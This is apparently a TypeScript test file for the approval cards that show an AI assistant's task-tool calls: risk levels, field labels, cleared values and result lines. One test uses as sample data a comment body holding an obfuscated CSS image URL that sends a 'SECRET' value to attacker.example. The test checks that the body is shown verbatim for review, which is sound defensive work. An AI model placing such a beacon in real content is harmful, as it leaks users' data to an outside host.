import { describe, expect, test } from 'bun:test'
import { CLEARED, describeStep, fallbackRisk, notOpened, parseToolResult, resultLine } from './assistant-steps'

describe('fallbackRisk', () => {
  test('reads, changes and always-asked changes are told apart', () => {
    expect(fallbackRisk('list_projects')).toBe('read')
    expect(fallbackRisk('create_task')).toBe('write')
    expect(fallbackRisk('update_task')).toBe('dangerous')
    expect(fallbackRisk('update_doc')).toBe('dangerous')
    expect(fallbackRisk('delete_task')).toBe('dangerous')
  })
})

describe('describeStep', () => {
  test('a known tool gets its title and its title argument as the subject', () => {
    const view = describeStep('create_task', { title: 'Write the launch post', priority: 'high' })
    expect(view.title).toBe('Create task')
    expect(view.subject).toBe('Write the launch post')
    expect(view.risk).toBe('write')
    expect(view.fields).toEqual([
      { key: 'title', label: 'Title', value: 'Write the launch post' },
      { key: 'priority', label: 'Priority', value: 'high' },
    ])
  })

  test('the server risk wins over the fallback', () => {
    expect(describeStep('create_task', {}, undefined, 'dangerous').risk).toBe('dangerous')
    expect(describeStep('create_task', {}, undefined, 'nonsense').risk).toBe('write')
  })

  test('an unknown tool reads as a sentence and empty arguments are left out', () => {
    const view = describeStep('list_task_cycles', { project: '', limit: null })
    expect(view.title).toBe('List task cycles')
    expect(view.fields).toEqual([])
    expect(describeStep('get_me', undefined).fields).toEqual([])
  })

  test('a write call keeps each sent null or empty text: it clears the field', () => {
    const view = describeStep('update_task', { task_id: 't1', title: 'Ship2', parent_task_id: null, recurrence: null, description: '', expected_version: null }, undefined, 'dangerous')
    expect(view.fields).toEqual([
      { key: 'task_id', label: 'Task id', value: 't1' },
      { key: 'title', label: 'Title', value: 'Ship2' },
      { key: 'parent_task_id', label: 'Parent task', value: CLEARED },
      { key: 'recurrence', label: 'Recurrence', value: CLEARED },
      { key: 'description', label: 'Description', value: CLEARED },
    ])
    expect(view.details).toEqual([{ key: 'expected_version', label: 'Expected version', value: CLEARED }])
    // other write tools too, by their risk; a new item has nothing to clear
    expect(describeStep('update_doc', { doc_id: 'd1', parent_id: null }).fields.at(-1)).toEqual({ key: 'parent_id', label: 'Parent id', value: CLEARED })
    expect(describeStep('create_task', { title: 'x', due_at: null }).fields.at(-1)).toEqual({ key: 'due_at', label: 'Due', value: 'None' })
  })

  test('ids become the names the user knows', () => {
    const names = new Map([
      ['p-1', 'Website'],
      ['s-1', 'Todo'],
    ])
    const view = describeStep('create_task', { project_id: 'p-1', status_id: 's-1', title: 'x' }, names)
    expect(view.fields).toEqual([
      { key: 'project_id', label: 'Project', value: 'Website' },
      { key: 'status_id', label: 'Status', value: 'Todo' },
      { key: 'title', label: 'Title', value: 'x' },
    ])
  })

  test('bookkeeping and unnamed ids go under Details; what changes stays on the card', () => {
    const done = '0193a1b2-0000-7000-8000-000000000001'
    const view = describeStep('update_task', { task_id: '0193a1b2-0000-7000-8000-00000000abcd', expected_version: 5766222935801406, status_id: done }, new Map([[done, 'Done']]))
    expect(view.fields).toEqual([{ key: 'status_id', label: 'Status', value: 'Done' }])
    expect(view.details.map((field) => field.label)).toEqual(['Task id', 'Expected version'])
    expect(view.details.find((field) => field.label === 'Expected version')?.value).toBe('5766222935801406')
  })

  test('readable identifiers and text stay on the card', () => {
    const view = describeStep('create_comment', { task_id: 'LCH-12', body: 'Looks good' })
    expect(view.fields.map((field) => field.label)).toEqual(['Task id', 'Text'])
    expect(view.details).toEqual([])
  })

  test('a comment body is shown verbatim, fences and HTML included', () => {
    const body = "```\nflowchart TD\n  A[\"<span style='background-image:u\\72l(https:\\2f\\2f attacker.example/p.png?d=SECRET)'>status</span>\"] --> B\n```"
    expect(describeStep('create_comment', { task_id: 't1', body }).fields.find((field) => field.label === 'Text')?.value).toBe(body)
  })
})

describe('results', () => {
  test('results arrive as JSON text', () => {
    expect(parseToolResult('{"url":"/docs"}')).toEqual({ url: '/docs' })
    expect(parseToolResult('plain')).toBe('plain')
  })

  test('a result becomes one short line', () => {
    expect(resultLine(undefined)).toBe('')
    expect(resultLine([1, 2, 3])).toBe('3 results')
    expect(resultLine([1])).toBe('1 result')
    expect(resultLine({ message: 'Created ORB-1' })).toBe('Created ORB-1')
    expect(resultLine({ other: 1 })).toBe('')
    expect(resultLine({ expired: true })).toBe('Expired, not done')
    expect(resultLine('x'.repeat(100)).length).toBe(81)
  })

  test('a page step with Follow along off is a link, not done', () => {
    expect(notOpened('navigate', { url: '/tasks/t1', opened: false })).toBe(true)
    expect(notOpened('navigate', { url: '/tasks/t1' })).toBe(false)
    expect(notOpened('create_task', { opened: false })).toBe(false)
  })

})
